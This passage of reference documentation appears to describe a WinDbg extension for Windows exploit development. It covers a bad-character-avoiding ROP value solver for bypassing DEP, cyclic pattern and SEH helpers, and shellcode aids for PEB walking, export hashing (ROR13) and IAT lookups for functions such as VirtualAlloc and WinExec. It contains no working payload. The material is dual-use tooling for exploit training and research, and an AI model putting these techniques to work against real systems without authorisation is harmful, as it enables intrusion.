`triage()` captured. Use `exploit.state()` to view it and `exploit.clear()` to
reset it. Run `triage()` again after the target moves to a different crash state.

### Automatic value construction

`rop.construct(register, value, badchars?)` solves the common DEP-bypass problem of loading a register with a value whose raw bytes contain badchars (e.g. `0x00001000` has three null bytes). It searches the loaded capability index for a short arithmetic gadget sequence that produces the target value with all stack-placed data badchar-free.

Seven recipes are tried in preference order (shortest chain first):

| # | Recipe | Gadgets | Stack data | How it works |
|---|--------|---------|-----------|--------------|
| 1 | direct | `pop dst` | V | V itself is badchar-free |
| 2 | negate | `pop dst` + `neg dst` | −V | Two's complement negation avoids the bad bytes |
| 3 | complement | `pop dst` + `not dst` | ~V | Bitwise complement avoids the bad bytes |
| 4 | two-add | `pop dst` + `pop scratch` + `add dst, scratch` | A, B | A + B = V, both A and B badchar-free |
| 5 | two-sub | `pop dst` + `pop scratch` + `sub dst, scratch` | A, B | A − B = V, both badchar-free |
| 6 | zero-add | `xor dst, dst` + `pop scratch` + `add dst, scratch` | V | When `pop dst` is unavailable but `xor` + `add` works |
| 7 | zero-sub-neg | `xor dst, dst` + `pop scratch` + `sub dst, scratch` + `neg dst` | V | 0 − V = −V, then neg(−V) = V |

For two-value decomposition (recipes 4–5), the solver tries ~25 candidate A values with uniform byte patterns (0x01010101, 0x11111111, etc.), then falls back to a single-byte exhaustive sweep. Each candidate is O(1) to check, so the search is instant.

The solver handles `ret N` padding and side-effect pops from multi-instruction gadgets automatically — junk values are emitted for clobbered registers and padding words compensate for stack adjustments.

```js
// Construct 0x1000 in edx avoiding null bytes
dx @$osed().rop.construct("edx", 0x1000, [0x00])

// Construct 0x40 in ecx avoiding nulls and newlines
dx @$osed().rop.construct("ecx", 0x40, [0x00, 0x0A, 0x0D])

// Direct construction when value is already clean
dx @$osed().rop.construct("eax", 0xDEADBEEF, [0x00])
```

`planRegisterSetup` also accepts an optional `badchars` array and solver callback, enabling automatic arithmetic fallback when a register value contains badchar bytes — instead of reporting the register as unsatisfied, it tries the solver recipes.

## Command Shortcuts

These are aliases backed by top-level commands.

| Shortcut | Underlying command | Example |
| --- | --- | --- |
| `pattern.create` | `pattern_create` | `dx @$osed().pattern.create(300, "msf")` |
| `pattern.offset` | `pattern_offset` | `dx @$osed().pattern.offset(0x39654138, "msf")` |
| `seh.visualize` | `seh` | `dx @$osed().seh.visualize()` |

## Shellcode Helpers

The `sc` namespace exposes module, PE, export, hash, and IAT helpers.

### Module and PE helpers

| Helper | Syntax | Example | Notes |
| --- | --- | --- | --- |
| `sc.peb` | `dx @$osed().sc.peb()` | `dx @$osed().sc.peb()` | Dumps the current PEB. |
| `sc.modules` | `dx @$osed().sc.modules()` | `dx @$osed().sc.modules()` | Lists loaded modules. |
| `sc.module_pages` | `dx @$osed().sc.module_pages(name)` | `dx @$osed().sc.module_pages("kernel32")` | Reports size and estimated 4 KiB page count. |
| `sc.page_summary` | `dx @$osed().sc.page_summary(name)` | `dx @$osed().sc.page_summary("kernel32")` | Buckets pages by `!vprot` protection value. |
| `sc.base` | `dx @$osed().sc.base(name)` | `dx @$osed().sc.base("kernel32")` | Resolves the module base address. |
| `sc.pe` | `dx @$osed().sc.pe(name)` | `dx @$osed().sc.pe("kernel32")` | Prints PE header fields for the module. |

### Export and hash helpers

| Helper | Syntax | Example | Notes |
| --- | --- | --- | --- |
| `sc.exports` | `dx @$osed().sc.exports(name, filter?)` | `dx @$osed().sc.exports("kernel32", "Virtual")` | Enumerates exported symbols. |
| `sc.resolve` | `dx @$osed().sc.resolve(module, symbol)` | `dx @$osed().sc.resolve("kernel32", "WinExec")` | Resolves one export to an address. |
| `sc.hashes` | `dx @$osed().sc.hashes(module, algorithm?)` | `dx @$osed().sc.hashes("kernel32", "crc32")` | Hashes named exports. |
| `sc.hash` | `dx @$osed().sc.hash(name, algorithm?)` | `dx @$osed().sc.hash("WinExec", "ROR13")` | Hashes one string. |
| `sc.hashresolve` | `dx @$osed().sc.hashresolve(module, hashValue, algorithm?)` | `dx @$osed().sc.hashresolve("kernel32", 0x7c0dfcaa, "ROR13")` | Resolves a hash back to a symbol. |
| `sc.algorithms` | `dx @$osed().sc.algorithms()` | `dx @$osed().sc.algorithms()` | Lists supported hash algorithms. |
| `sc.exportdir` | `dx @$osed().sc.exportdir(module)` | `dx @$osed().sc.exportdir("kernel32")` | Shows the export directory location and metadata. |
| `sc.export` | `dx @$osed().sc.export(module, symbol)` | `dx @$osed().sc.export("kernel32", "GetProcAddress")` | Shows export address and forwarder data. |
| `sc.exportat` | `dx @$osed().sc.exportat(module, ordinalIndex)` | `dx @$osed().sc.exportat("kernel32", 842)` | Resolves an export by ordinal index. |
| `sc.exportwalk` | `dx @$osed().sc.exportwalk(module, symbol?, verbose?)` | `dx @$osed().sc.exportwalk("kernel32", "GetProcAddress", true)` | Walks the export tables step by step. |

### IAT helpers

| Helper | Syntax | Example | Notes |
| --- | --- | --- | --- |
| `sc.iat` | `dx @$osed().sc.iat(module?, filter?)` | `dx @$osed().sc.iat("app.exe", "Virtual")` | Enumerates imported addresses for a module, optionally filtering by DLL or symbol substring. |
| `sc.iat_find` | `dx @$osed().sc.iat_find(symbol)` | `dx @$osed().sc.iat_find("VirtualAlloc")` | Searches all loaded modules for matching IAT entries. |
| `sc.iat_ptr` | `dx @$osed().sc.iat_ptr(module, symbol)` | `dx @$osed().sc.iat_ptr("app.exe", "VirtualAlloc")` | Resolves an IAT slot and target pointer for one symbol. |
| `sc.iat_scan` | `dx @$osed().sc.iat_scan(badchars?)` | `dx @$osed().sc.iat_scan("00 0A 0D")` | Lists the IAT slots of every loaded module and flags which slot addresses are free of bad characters. |

## Runtime Helpers

These are exposed on `osed` for inspection and cleanup, but they are not part of the command registry.

| Helper | Syntax | Example | Notes |
| --- | --- | --- | --- |
| `last_result` | `dx @$osed().last_result()` | `dx @$osed().last_result()` | Returns the full structured result from the last command. |
| `last_summary` | `dx @$osed().last_summary()` | `dx @$osed().last_summary()` | Returns a compact summary of the last command result. |
| `clear_last_result` | `dx @$osed().clear_last_result()` | `dx @$osed().clear_last_result()` | Clears the stored result snapshot. |
| `can_execute` | `dx @$osed().can_execute(address)` | `dx @$osed().can_execute(0x0012F800)` | Returns the executable field from normalized memory evidence without a separate analysis path. |
